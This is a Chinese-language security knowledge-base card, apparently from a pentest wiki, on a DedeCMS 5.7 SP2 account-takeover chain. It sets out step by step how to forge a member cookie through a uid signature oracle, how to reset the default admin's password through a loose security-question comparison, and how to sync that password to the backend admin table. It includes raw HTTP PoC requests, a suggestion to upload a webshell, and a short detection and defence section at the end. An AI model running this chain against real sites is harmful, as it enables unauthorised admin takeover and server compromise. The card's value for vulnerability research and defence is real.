---
id: web-generic-auth-dedecms-frontend-cookie-reset-admin-password-chain
title: DedeCMS 5.7 SP2 前台组合接管管理员：DedeUserID 伪造登录会员管理员 + 密保重置，再经会员中心改 dede_admin 口令
type: scenario
domain: web
path: web/generic/auth
technique: dedecms-frontend-cookie-oracle-reset-admin-chain
tags:
- dedecms
- php
- auth-bypass
- password-reset
- cookie
- account-takeover
- chain
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V973
  verified_at: '2026-11-20T16:35:22+08:00'
  notes: 已对照原文与图05-11、16核对：uid=intval 后为 1 的签名 oracle 伪造 DedeUserID 登录 admin 会员、safequestion=0.0 弱比较取 key（图08-11 含 10 分钟冷却与非法提交，均如实记录）、最终用新口令登录后台的链路与原文一致；dede_member 改密同步 dede_admin 一步依据原文文字（图11 找回密码第二步用户名为 admin），未独立源码验证，卡 confidence=medium 合理。原文未给受影响区间（仅站点被识别为 5.7 SP2），未设 affected_versions。未复现。
url: /docs/web/generic/auth/web-generic-auth-dedecms-frontend-cookie-reset-admin-password-chain/
draft: false
kb_aliases:
- DedeCMS 前台组合拳拿管理员
- DedeUserID 伪造 加 密保重置
- dede_member 改 dede_admin
- 织梦前台接管后台管理员
- DedeCMS 任意用户登录组合
---

## 一句话结论

DedeCMS 5.7 SP2 前台存在两个可组合的认证缺陷：用 `member/index.php?uid=` 的签名 oracle 伪造 `DedeUserID` 登录 mid=1 的管理员会员，再用 `resetpassword.php` 的密保松散比较重置该账号口令；由于会员管理员（matt=10）在前台账户设置里改密会同步 `dede_admin` 表，组合后即拿到 `/dede` 后台管理员口令。

## 原理

- **第一步，DedeUserID 签名 oracle**：会员认证 Cookie 的签名是 `substr(md5(cfg_cookie_encode.DedeUserID),0,16)`；`/member/index.php?uid=<值>` 会把 uid 写入 `last_vid` 并返回同一算法生成的 `last_vid__ckMd5`，等于替攻击者签名任意 uid。把 Cookie 名换成 `DedeUserID`/`DedeUserID__ckMd5` 即可登录对应会员；`intval('00001')=1` 等前导零写法可对准 mid=1 的默认管理员。
- **第二步，密保弱比较重置**：`resetpassword.php?dopost=safequestion` 用 `==` 松散比较库中 safequestion/safeanswer；未设密保的账号库中值为 `'0'` 与空串，提交 `safequestion=0.0`（非空且 `=='0'`）、`safeanswer=` 空即可通过，服务端生成临时 key 并在跳转链接中返回，访问后即可改该会员口令。
- **第三步，dede_member 到 dede_admin**：前台找回密码只改 `dede_member` 表；DedeCMS 的后台管理员口令在独立的 `dede_admin` 表。默认管理员同时是会员表中的 mid=1、matt=10 的管理员会员，登录前台管理员账号后，会员中心的账户设置改密功能会写 `dede_admin`，这一步才真正改掉 `/dede` 后台口令。
- **为什么能组合**：两个缺陷一个负责获得管理员会员身份、一个负责改其口令，身份与改密能力互补；后台目录再由信息泄露（如 data/mysqli_error_trace.inc 或路径爆破）得到，即可用新口令登录后台。

## 触发条件

- 目标为 DedeCMS 5.7 SP2 一类存在前台签名 oracle 与密保弱比较的版本；
- 会员模块开启，`/member/index.php` 接受 uid 参数，`/member/resetpassword.php` 可未授权访问；
- 默认管理员在会员表中存在（mid=1、matt=10）且未设置密保；
- 已知或可发现后台目录；验证码可手工通过。

## 利用步骤

1. 请求 `/member/index.php?uid=00001`，从响应 Set-Cookie 取得 `last_vid__ckMd5`。
2. 设置 Cookie `DedeUserID=00001`（intval 后为 1）与同值签名，访问 `/member/`，确认已登录管理员会员。
3. 请求 `/member/resetpassword.php?dopost=safequestion&safequestion=0.0&safeanswer=&id=1`，从跳转链接取得 key，访问重置页设置新口令。
4. 用新口令登录前台管理员会员，在账户设置中再次修改密码，使 `dede_admin` 表口令同步更新。
5. 用该口令登录 `/dede` 后台，上传 webshell 或使用后台功能继续利用。

## PoC

```http
GET /member/index.php?uid=00001 HTTP/1.1
Host: target

HTTP/1.1 200 OK
Set-Cookie: last_vid=00001; path=/
Set-Cookie: last_vid__ckMd5=<16位签名>; path=/
```

```http
GET /member/ HTTP/1.1
Host: target
Cookie: DedeUserID=00001; DedeUserID__ckMd5=<16位签名>
```

```http
GET /member/resetpassword.php?dopost=safequestion&safequestion=0.0&safeanswer=&id=1 HTTP/1.1
Host: target
```

响应跳转 `resetpassword.php?dopost=getpasswd&id=1&key=<临时key>`，访问后改密，再在前台管理员账户设置中改一次以写入 dede_admin。

## 变体与关联

- [[web-generic-auth-cookie-dedecms-member-index-uid-md5-oracle]]：第一步签名 oracle 的详细原理与 PoC；该卡已注明会员身份不等于后台会话。
- [[web-generic-auth-dedecms-resetpassword-safequestion-weak-compare]]：第二步密保弱比较的详细原理与 PoC；该卡已注明只改 member 表。
- 本卡的价值是补齐两者之间“会员管理员改密写 dede_admin”的一步，形成到 `/dede` 后台的完整链。
- 变体：后台目录可通过 data/mysqli_error_trace.inc 泄露或旁站路径复用获得；若目标管理员未在会员表、账号已设密保、或会员中心改密不写 dede_admin，则链断。
- 边界：5.7 SP2 之后版本若修复任一缺陷或改为严格比较，组合失效。

## 检测与防御

- 检测：短时间内出现 uid 为前导零的 member/index.php 请求，随后 resetpassword 请求与 dede_admin 口令变更；同一会话从会员中心跳转后台登录。
- 防御：升级并修复签名 oracle 与密保比较缺陷；禁止把用户可控值写入带签名 Cookie；密保校验用严格比较并强制设置密保；会员管理员改密与后台管理员口令解耦；后台启用二次认证与登录告警。
